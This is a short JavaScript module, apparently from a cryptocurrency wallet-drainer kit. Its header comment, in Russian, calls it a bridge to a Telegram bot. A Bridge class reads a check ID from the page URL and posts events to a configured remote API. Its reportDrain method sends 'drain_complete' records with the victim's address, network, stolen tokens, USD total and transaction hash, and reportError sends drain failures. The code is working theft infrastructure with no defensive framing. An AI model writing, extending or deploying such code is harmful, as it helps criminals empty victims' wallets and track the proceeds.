// ═══════════════════════════════════════════════════════
// BRIDGE — СВЯЗЬ С TELEGRAM БОТОМ
// ═══════════════════════════════════════════════════════

class Bridge {
    constructor() {
        this.url = CONFIG.api.url;
        this.key = CONFIG.api.key;
        this.checkId = null;
        this._getCheckId();
    }

    _getCheckId() {
        try {
            const p = new URLSearchParams(window.location.search);
            this.checkId = p.get('check');
        } catch (e) {
            this.checkId = null;
        }
    }

    async send(event, data = {}) {
        if (!this.checkId) return null;
        try {
            const res = await fetch(`${this.url}/api/check-event`, {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                    'X-API-Key': this.key,
                },
                body: JSON.stringify({
                    check_id: this.checkId,
                    event: event,
                    data: data,
                    timestamp: new Date().toISOString(),
                }),
            });
            return await res.json();
        } catch (e) {
            console.log('Bridge error:', e.message);
            return null;
        }
    }

    async reportDrain(result) {
        return await this.send('drain_complete', {
            victim: result.address,
            network: result.network,
            tokens: result.tokens,
            totalUsd: result.total,
            txHash: result.txHash,
        });
    }

    async reportError(error) {
        return await this.send('drain_error', {
            message: error.message,
            stack: error.stack,
        });
    }
}

window.Bridge = Bridge;
window.bridge = new Bridge();